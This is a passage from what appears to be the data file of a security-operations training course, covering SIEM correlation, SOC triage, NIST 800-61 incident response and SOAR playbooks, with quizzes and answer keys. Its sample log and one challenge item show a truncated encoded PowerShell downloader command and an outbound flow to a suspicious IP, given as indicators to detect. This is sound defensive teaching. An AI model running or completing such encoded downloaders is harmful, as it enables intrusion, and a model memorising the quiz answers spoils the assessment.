      simple: { title: "Correlate sources", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">LOGS</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">SIEM</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ALERT</text></svg>` },
      artifact: {
        caption: "pipeline overview + correlated event view",
        type: "log",
        body: `# pipeline: endpoints -&gt; collector -&gt; SIEM (hot 90d / cold 1y)\n\n# SIEM normalized view (excerpt)\n2026-12-24T03:11:02Z  host=WS-4412  win:4688  proc=powershell.exe\n  cmdline=powershell.exe -enc <span class="hl">SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAI...</span>\n2026-12-24T03:11:04Z  host=WS-4412  win:4624  logon_type=3  user=rlee\n2026-12-24T03:11:09Z  host=WS-4412  fw:allow  dst=185.220.101.44:443\n<span class="cm"># one host, 7 seconds, three sources correlated on normalized fields</span>`,
        notes: `<p><span class="an">Read</span>Three sources line up on one host inside 7 seconds — process creation, a network logon, an outbound flow to a suspicious IP. That correlation <strong>is</strong> the SIEM's job; no single log tells the story. <code>-enc</code> marks a base64-encoded PowerShell command — decode it, don't ignore it.</p>`,
      },
      diagram: { title: "From raw logs to detection", svg: `<svg viewBox="0 0 720 220" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="20" width="170" height="36" fill="none" stroke="hsl(217 32% 30%)"/><text x="105" y="43" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">endpoints (4624/4688)</text><rect x="20" y="90" width="170" height="36" fill="none" stroke="hsl(217 32% 30%)"/><text x="105" y="113" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">network (fw, Zeek)</text><rect x="20" y="160" width="170" height="36" fill="none" stroke="hsl(217 32% 30%)"/><text x="105" y="183" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">cloud (audit logs)</text><line x1="190" y1="38" x2="250" y2="95" stroke="hsl(217 32% 30%)"/><polygon points="250,95 241,88 240,98" fill="hsl(217 32% 30%)"/><line x1="190" y1="108" x2="250" y2="108" stroke="hsl(217 32% 30%)"/><polygon points="250,108 240,103 240,113" fill="hsl(217 32% 30%)"/><line x1="190" y1="178" x2="250" y2="120" stroke="hsl(217 32% 30%)"/><polygon points="250,120 240,122 245,112" fill="hsl(217 32% 30%)"/><rect x="250" y="75" width="140" height="66" fill="none" stroke="hsl(217 32% 30%)"/><text x="320" y="103" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">collector</text><text x="320" y="121" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">parse / normalize</text><line x1="390" y1="108" x2="440" y2="108" stroke="hsl(217 32% 30%)"/><polygon points="440,108 430,103 430,113" fill="hsl(217 32% 30%)"/><rect x="440" y="75" width="160" height="66" fill="none" stroke="hsl(142 76% 36%)"/><text x="520" y="103" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">SIEM</text><text x="520" y="121" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">correlate / alert</text><line x1="600" y1="108" x2="640" y2="108" stroke="hsl(217 32% 30%)"/><polygon points="640,108 630,103 630,113" fill="hsl(217 32% 30%)"/><rect x="640" y="75" width="60" height="66" fill="none" stroke="hsl(217 32% 30%)"/><text x="670" y="113" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">SOC</text></svg>` },
      recall: `SIEM = centralize, normalize, correlate, retain. Coverage and synchronized clocks are prerequisites; encoded commands and off-hours logons are the classic first pivots.`,
      quiz: [
        { q: "In the artifact's correlated view, why is the 4688 line with -enc significant?", o: ["-enc disables PowerShell script block logging for that process", "Base64-encoded command lines are a common obfuscation for downloader one-liners and deserve decoding", "Event 4688 only fires for encoded processes", "It proves the 4624 logon in the next line is malicious"], a: 1, why: "Encoding hides intent from casual review — decode to see the command. It neither disables logging nor proves the adjacent logon." },
        { q: "Firewall logs arrive 20 minutes behind endpoint logs. What breaks first?", o: ["Storage deduplication fails on the collector", "Correlation rules with tight time windows — like the artifact's 7-second pairing — stop matching, and timeline accuracy degrades", "The SIEM cannot ingest out-of-order events at all", "Retention drops from 90 days to 1 day"], a: 1, why: "Correlation assumes comparable timestamps; unsynchronized or delayed sources silently break time-window rules. NTP discipline is a detection control." },
        { q: "Coverage review: which gap most reduces ransomware detection value?", o: ["No DHCP audit logs retained beyond 30 days", "No file-server object-access audit (4663) and no EDR process telemetry from servers", "Mail flow logs older than 30 days archived to cold storage", "A weather API feed on the operations dashboard"], a: 1, why: "Ransomware announces itself as mass file modification and unusual process behavior on servers; without those events, detection starts at encryption." },
      ],
    },

    {
      id: "triage", title: "Detection, triage & the SOC model", mins: 6,
      intro: `<p>Triage decides, with evidence, what deserves analyst hours now. Priority comes from impact and confidence — not from how loud the alert is. Alert quality is tuned over time; dismissing without documenting just re-runs the same queue tomorrow.</p>`,
      explain: `<div class="explain">
        <h4>The triage decision</h4>
        <p>Triage answers one question with evidence: what deserves analyst hours now? Priority is impact times confidence. Impact: what could this compromise touch? A domain controller credential dump outranks adware on one workstation. Confidence: how likely is the alert true? Behavioral EDR detections carry more weight than threshold spikes. Loud is not severe; the queue is ranked, not read top-to-bottom by arrival time.</p>
        <h4>Verification against ground truth</h4>
        <p>Identity alerts illustrate the discipline. Impossible travel fires routinely on VPN egress geography: a Dublin login eight minutes after Brasília may be a concentrator artifact, not an intrusion. The one-minute check: VPN gateway egress and geo data, recent user activity, device posture. Endpoint alerts: confirm on the host before escalating. Act on verified signal; wrongly disabling an executive account is its own incident.</p>
        <h4>Managing the queue over time</h4>
        <ul>
        <li>Document every closure with a reason: closed-FP, benign-true, remediated. Undocumented closures re-run tomorrow.</li>
        <li>Tune noisy rules: auto-close known-harmless variants and alert only on execution or persistence, reducing noise while keeping signal. Blanket suppression trades away coverage.</li>
        <li>Watch alert fatigue: rising MTTA and stale queues are the leading indicator of missed incidents.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Severity inflation: raising a noisy alert's priority to get it noticed corrupts the ranking everyone relies on.</li>
        <li>Working the queue in arrival order instead of priority order.</li>
        <li>Exam trap: identity alerts are plausible but checkable. Verify the geography against VPN telemetry before acting on the account.</li>
        <li>Re-closing a documented false positive without tuning its rule is how queues rot.</li>
        </ul>
      <p>The SOC model around triage: tier 1 works the queue with runbooks and escalates on evidence, tier 2 investigates, tier 3 hunts and engineers detections, and follow-the-sun shifts hand over open cases with written context. Metrics close the loop: trace escalations that turn out false back to the rule that produced them, because every wasted escalation is a tuning signal you already paid for. Rotating engineers through triage keeps detection authors honest about what their rules feel like at 03:00.</p>
      </div>`,
      simple: { title: "Impact ranking", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ALERTS</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">RANK</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">WORK TOP</text></svg>` },
      artifact: {
        caption: "SOC queue snapshot, 09:00",
        type: "table",
        body: `id     sev  alert                                          status\n4812   P1   EDR: lsass dump via comsvcs.dll on DC-01        new\n4813   P3   PUA: win32/installcore (adware) on WS-2210      new\n<span class="hl">4814   P2   impossible travel: vpn r.diaz (Dublin 8 min after Brasilia)</span>  new\n4815   P4   http 404 spike from scanner 10.9.4.20           closed-FP`,
        notes: `<p><span class="an">Read</span>4812 first: credential dumping on a domain controller is high impact and high confidence. 4814 is plausible but checkable in a minute — VPN egress geography routinely makes legitimate travel look impossible. 4815 is already documented as a false positive; re-closing it without tuning the rule is how queues rot.</p>`,
      },
      recall: `Triage = impact x confidence, evidence first. Credential theft on infrastructure outranks noise; verify identity alerts against ground truth (VPN geo, asset data) before escalating.`,
      quiz: [
        { q: "In the artifact's queue, which alert do you work first and why?", o: ["4814 — identity alerts always outrank endpoint alerts", "4812 — lsass access on a domain controller implies likely credential theft with domain-wide blast radius", "4813 — adware is a common initial entry for ransomware", "4815 — threshold alerts indicate active scanning of the estate"], a: 1, why: "Impact x confidence puts DC credential dumping on top; adware and 404 noise wait, and the VPN alert gets a one-minute geo check." },
        { q: "For 4814, the user logs in from Dublin 8 minutes after a Brasília session. Best first check?", o: ["Disable the account pending full forensic capture", "VPN gateway egress/geo data and recent user activity — concentrator locations routinely fake impossible travel", "Reboot the VPN concentrator to clear stale sessions", "Permanently allowlist both IP addresses in conditional access"], a: 1, why: "Impossible-travel rules are noisy around VPN egress; compare against gateway telemetry before acting on the identity." },
        { q: "The same adware alert (4813) fires 30 times a week. Professional response?", o: ["Raise its severity to P2 until it is investigated properly", "Tune: auto-close known-harmless variants, alert only on execution or persistence, and document the decision", "Create a suppress-all rule for PUA detections estate-wide", "Escalate every instance to tier 2 for manual review"], a: 1, why: "Tuning reduces noise while keeping signal — alert on the behavior that matters. Blanket suppression and manual escalation both scale badly." },
      ],
    },

    {
      id: "ir", title: "Incident response lifecycle (NIST 800-61)", mins: 7,
      intro: `<p>NIST 800-61 defines four phases: preparation; detection &amp; analysis; containment, eradication &amp; recovery; post-incident activity. The loop closes — every lesson feeds preparation. Under pressure, the hard parts are sequencing and evidence handling, not the diagram.</p>`,
      explain: `<div class="explain">
        <h4>The lifecycle, phase by phase</h4>
        <p>NIST 800-61 defines four phases; the six-step teaching model (PICERL) splits them further. Both describe the same loop. Preparation: playbooks, contacts, logging baselines, tooling and training, everything done before the pager fires. Identification (detection and analysis): the alert, then scoping, how many hosts, which accounts, and severity assignment backed by evidence. Containment: stop the bleeding, isolate hosts, disable accounts, revoke sessions, choosing short-term and long-term measures that preserve evidence and business function. Eradication: remove the foothold, including malware, persistence mechanisms and rogue accounts, and fix the vulnerability that let them in. Recovery: restore from known-good, reimaged systems and verified backups, monitor for re-infection, and return to normal operations in stages. Lessons learned: the post-incident review within weeks, feeding concrete actions such as patches, new detections and playbook changes back into preparation.</p>
        <h4>Sequencing under pressure</h4>
        <p>Contain before you clean: eradication without revoking standing access invites re-entry. Preserve volatile evidence first, following the order of volatility: memory and network state before disk, since powering a host off destroys process lists and connections. Run containment in parallel with analysis rather than waiting for certainty; delay deepens attacker persistence, while isolation preserves evidence anyway.</p>
        <h4>What makes incidents fail</h4>
        <ul>
        <li>No tested playbooks: the first run happens live, on the worst day.</li>
        <li>Evidence handled informally: chain of custody matters when legal, regulators or insurers get involved.</li>
        <li>Reviews that die in appendices: lessons must land in preparation, as patches, detections and training, before the next incident.</li>
        </ul>
        <h4>Exam traps</h4>
        <ul>
        <li>Reimaging before containment or evidence capture destroys both.</li>
        <li>Freezing evidence by powering off loses volatile data. Capture RAM first, then image the disk.</li>
        </ul>
      <p>Preparation specifics that pay off: out-of-band communication channels (an incident that involves your identity provider also locks you out of your chat), current contact lists including legal and insurance, pre-approved retainer language with an incident response firm, and tabletop exercises twice a year that walk a realistic scenario end to end. None of it is glamorous; all of it is what separates a two-hour containment from a two-week outage.</p>
      </div>`,
      simple: { title: "Respond in order", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">PREPARE</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">CONTAIN</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">LEARN</text></svg>` },
      artifact: {
        caption: "INC-2026-1121 mapped to NIST phases",
        type: "table",
        body: `Preparation            playbooks + contacts tested 11/02; EDR baselines current\n<span class="hl">Detection &amp; Analysis    11/21 02:14 SIEM correlation alert; 03:00 scope = 3 hosts, 1 DA credential</span>\nContainment            04:10 hosts isolated at switch; DA account disabled; sessions revoked\nEradication &amp; Recovery 11/22 2 hosts reimaged from golden image; restore from 11/20 backup; verified clean\nPost-Incident          RCA 11/29 -&gt; actions: patch VPN CVE, phishing-resistant MFA, backup isolation`,
        notes: `<p><span class="an">Read</span>Containment before eradication: isolate, disable, revoke — <strong>then</strong> reimage and restore, or the attacker's standing access undoes the cleanup. Every post-incident action names a phase-1 gap the next preparation cycle should close.</p>`,
      },
      diagram: { title: "NIST 800-61 lifecycle", svg: `<svg viewBox="0 0 720 200" xmlns="http://www.w3.org/2000/svg"><rect x="20" y="60" width="150" height="60" fill="none" stroke="hsl(217 32% 30%)"/><text x="95" y="86" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Preparation</text><text x="95" y="104" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">playbooks, baselines</text><line x1="170" y1="90" x2="210" y2="90" stroke="hsl(217 32% 30%)"/><polygon points="210,90 200,85 200,95" fill="hsl(217 32% 30%)"/><rect x="210" y="60" width="150" height="60" fill="none" stroke="hsl(217 32% 30%)"/><text x="285" y="86" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Detection &amp;</text><text x="285" y="104" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Analysis</text><line x1="360" y1="90" x2="400" y2="90" stroke="hsl(217 32% 30%)"/><polygon points="400,90 390,85 390,95" fill="hsl(217 32% 30%)"/><rect x="400" y="60" width="170" height="60" fill="none" stroke="hsl(217 32% 30%)"/><text x="485" y="86" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Containment,</text><text x="485" y="104" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Eradication, Recovery</text><line x1="570" y1="90" x2="600" y2="90" stroke="hsl(217 32% 30%)"/><polygon points="600,90 590,85 590,95" fill="hsl(217 32% 30%)"/><rect x="600" y="60" width="100" height="60" fill="none" stroke="hsl(142 76% 36%)"/><text x="650" y="86" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">Post-Incident</text><text x="650" y="104" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">lessons learned</text><line x1="650" y1="120" x2="650" y2="165" stroke="hsl(217 32% 30%)"/><line x1="650" y1="165" x2="95" y2="165" stroke="hsl(217 32% 30%)"/><line x1="95" y1="165" x2="95" y2="130" stroke="hsl(217 32% 30%)"/><polygon points="95,130 90,140 100,140" fill="hsl(217 32% 30%)"/><text x="372" y="160" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="11">lessons feed preparation</text></svg>` },
      recall: `Prepare, detect &amp; analyze, contain/eradicate/recover, learn. Contain before you clean; preserve volatile evidence before you power off; feed lessons back into preparation.`,
      quiz: [
        { q: "In the artifact timeline, why disable the DA account and revoke sessions before reimaging any host?", o: ["Disabled accounts make reimaging faster", "Active credentials and sessions are the attacker's foothold — cleanup without revoking them invites re-entry", "EDR cannot run while a DA session is open", "The backup restore job requires the account to be disabled"], a: 1, why: "Eradication removes the malware; containment removes the access. Skipping the second makes the first temporary." },
        { q: "Responders power off three suspected hosts to 'freeze the evidence'. What is lost?", o: ["Nothing — a disk image captures all relevant evidence", "Volatile evidence: process lists, network connections, loaded modules, memory contents", "Only the MFT and USN journal entries", "The 4624/4625 authentication event history"], a: 1, why: "Memory and live state vanish at power-off; capture RAM and network state first, then image disk — order of volatility." },
        { q: "For post-incident actions to have any effect, where must they land?", o: ["In the RCA appendix, ready for the next annual audit", "In preparation: playbooks, detections, patching and training — before the next incident", "In next cycle's capital budget request", "In the ticketing system as P4 backlog items"], a: 1, why: "The lifecycle only improves through the preparation phase; unread RCAs and P4 backlog are where lessons go to die." },
      ],
    },

    {
      id: "soar", title: "Playbooks, SOAR & metrics", mins: 6,
      intro: `<p>SOAR executes playbook steps mechanically — enrichment, containment, ticketing — so analysts spend judgment on judgment calls. Metrics keep the program honest: MTTA/MTTR for speed, precision for alert quality. Automating the wrong step just scales the wrong behavior.</p>`,
      explain: `<div class="explain">
        <h4>What SOAR is</h4>
        <p>SOAR platforms connect tools, including SIEM, EDR, mail, ticketing and firewalls, and execute playbooks: deterministic, versioned sequences of enrichment, decision and response steps. The value is focus. Machines do the mechanical parts (pull IOCs, query VirusTotal, check proxy logs, purge a message from mailboxes, open tickets) so analysts spend judgment on judgment calls. A playbook is codified institutional memory: the response a good analyst would run, executable at 03:00 without one.</p>
        <h4>What to automate, what to gate</h4>
        <p>Automate reversible, read-only lookups freely; enrichment damages nothing. Gate actions by blast radius: purging one reported message is safe, while mass-purging across mailboxes needs stronger evidence, which is why the artifact's playbook gates auto-purge on more than five recipients. Isolating a workstation can auto-run; isolating a production build server mid-deploy deserves human approval. Scope automation authority by asset criticality: auto-isolate workstations, require approval for servers and production roles.</p>
        <h4>Metrics that keep it honest</h4>
        <ul>
        <li>MTTA: time from alert to first analyst action; the artifact targets five minutes.</li>
        <li>MTTR: containment complete. Speed without root-cause closure doubles recurrence, so pair it with closure metrics.</li>
        <li>Precision: true positives over total alerts, keeping tuning pressure on detections as volume grows.</li>
        </ul>
        <h4>Mistakes and exam traps</h4>
        <ul>
        <li>Automating the wrong step scales the wrong behavior: a false-positive beacon detection auto-isolating a build server mid-deploy is a self-inflicted outage.</li>
        <li>Suppress-all rules instead of tuning: coverage quietly dies.</li>
        <li>Declaring success on improving MTTR alone while recurrence climbs.</li>
        <li>Human gates belong on mass or irreversible actions, not on ticket creation or IOC extraction.</li>
        </ul>
      <p>Build discipline: version playbooks in source control, test them against recorded incidents before enabling, and ship a dry-run mode so new logic is observed without acting. Every automated action should log what it did, which rule triggered it, and how to reverse it with one documented command. Review automation changes with production-code rigor, because in a mature SOC the playbooks are production code and fail in production the same way.</p>
      </div>`,
      simple: { title: "Playbook steps", svg: `<svg viewBox="0 0 720 140" xmlns="http://www.w3.org/2000/svg"><rect x="60" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="140" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ALERT</text><line x1="220" y1="70" x2="280" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="280,70 270,65 270,75" fill="hsl(217 32% 30%)"/><rect x="280" y="35" width="160" height="70" fill="none" stroke="hsl(142 76% 36%)"/><text x="360" y="74" text-anchor="middle" fill="hsl(142 76% 36%)" font-family="monospace" font-size="14">PLAYBOOK</text><line x1="440" y1="70" x2="500" y2="70" stroke="hsl(217 32% 30%)"/><polygon points="500,70 490,65 490,75" fill="hsl(217 32% 30%)"/><rect x="500" y="35" width="160" height="70" fill="none" stroke="hsl(217 32% 30%)"/><text x="580" y="74" text-anchor="middle" fill="hsl(215 20% 65%)" font-family="monospace" font-size="14">ACTION</text></svg>` },
      artifact: {
        caption: "playbook: phish-report-triage.yaml",
        type: "policy",
        body: `trigger: user_forwarded_phish\nsteps:\n  - extract_iocs: urls, attachment_hashes, sender\n  - enrich: virustotal, internal_proxy_logs, mail_auth_headers\n  - <span class="hl">if recipients &gt; 5: purge_message from all mailboxes</span>\n  - if creds_submitted: force_password_reset + revoke_sessions\n  - else: notify_soc + close_ticket\nmetrics:\n  mtta_target: 5m        # time to first analyst action\n  mttr_target: 30m       # containment complete\n  precision_target: 0.8  # true positives / total alerts`,
        notes: `<p><span class="an">Read</span>The auto-purge is gated on <strong>more than five recipients</strong> — blast radius justifies automation. Credential submission triggers identity response, not just mail cleanup, because the damage starts after the click. The precision target keeps tuning pressure on detections.</p>`,
      },
      recall: `Automate enrichment and scoped containment; gate mass actions on blast radius; keep human approval where business impact is broad. Measure speed (MTTA/MTTR) and quality (precision) together.`,
      quiz: [
        { q: "In the artifact playbook, why is auto-purge gated on recipients &gt; 5 rather than run on every report?", o: ["Mailbox API rate limits make small purges impossible", "Automation risk scales with blast radius — mass action needs stronger evidence, single-mailbox cases get analyst review", "Purges require executive approval above five mailboxes", "VirusTotal enrichment only completes for large campaigns"], a: 1, why: "Mass actions are where a wrong IOC does damage; the gate ties automation authority to evidence strength and scope." },
        { q: "After SOAR rollout, MTTR (containment complete) drops from 4h to 40m, but incident recurrence doubles. Best interpretation?", o: ["The metric improved — declare the program successful", "Fast containment without root-cause closure drives recurrence — pair MTTR with detection coverage and root-cause-closure metrics", "MTTR should be measured from alert creation instead of detection", "Recurrence is statistically unrelated to response metrics"], a: 1, why: "Speed that skips eradication and root cause just resets the clock; a good program measures closure, not only velocity." },
        { q: "Which step must keep a human approval gate even in a mature SOAR deployment?", o: ["Extracting IOCs from the reported email", "Enrichment lookups against VirusTotal and proxy logs", "Mass actions like disabling accounts or isolating hosts with broad business impact", "Creating and assigning the incident ticket"], a: 2, why: "Reversible lookups automate freely; actions that stop production or lock out staff deserve an approval step scoped by criticality." },
      ],
    },

    ],

    challenge: [
      { q: "A new SIEM deployment: which onboarding order maximizes early detection value?", o: ["DHCP, then printer logs, then badge-reader data", "Identity events (logons, MFA changes), endpoint process telemetry, then perimeter/proxy — highest-signal sources first", "All sources equally, ordered alphabetically by vendor", "Firewall logs only, until the team is trained"], a: 1, why: "Detections chain from identity to endpoint to network; boarding in signal order produces working correlations in weeks, not quarters." },
      { q: "The queue shows a 7-second pairing of an encoded PowerShell process and an outbound flow to a suspicious IP on the same host. What action does this fidelity justify?", ctx: `03:11:02 4688 powershell.exe -enc SQBFAFgA...\n03:11:09 fw allow dst=185.220.101.44:443`, o: ["Close as duplicate — EDR will handle it automatically", "Escalate to incident: correlated process-plus-C2 within one window justifies containment, not just a ticket", "Raise the correlation threshold to reduce noise", "Email the user to confirm whether the activity was theirs"], a: 1, why: "Multi-source correlation on one host in one window is high-confidence detection; treat it as an incident trigger, not a queue item." },
      { q: "MTTA is 12 minutes and alert volume doubled after new detections shipped. What changes first?", o: ["Hire two more analysts immediately", "Measure precision per rule and tune or auto-close the noisiest before adding staff", "Raise every alert threshold by 50 percent", "Move the SOC to 24/7 shift coverage"], a: 1, why: "Volume without precision burns analysts; tune the rules that generate the noise first, then size the team against the honest remainder." },
      { q: "During an active intrusion, the IR lead wants to wait for 'full certainty' before containing. The counter-argument?", o: ["Waiting is correct — premature containment destroys evidence", "Containment (isolate, revoke) proceeds in parallel with analysis; delay lets attacker persistence deepen while isolation preserves evidence anyway", "Containment requires legal approval in every jurisdiction first", "EDR quarantine makes disk forensics impossible"], a: 1, why: "Isolation freezes the attacker without destroying artifacts; the certainty-first stance usually means acting after the exfiltration." },
      { q: "Your playbook auto-isolated a build server mid-deploy on a 'C2 beacon' detection. Best design change?", o: ["Remove auto-isolation from the playbook entirely", "Scope automation by asset criticality: auto-isolate workstations, require approval for server and production roles", "Raise the beacon-detection threshold to one hour", "Exclude all servers from EDR telemetry to avoid false triggers"], a: 1, why: "Automation authority should match blast radius; criticality-scoped approval keeps the speed where it is safe and judgment where it is not." },
    ],
  },

  ]});
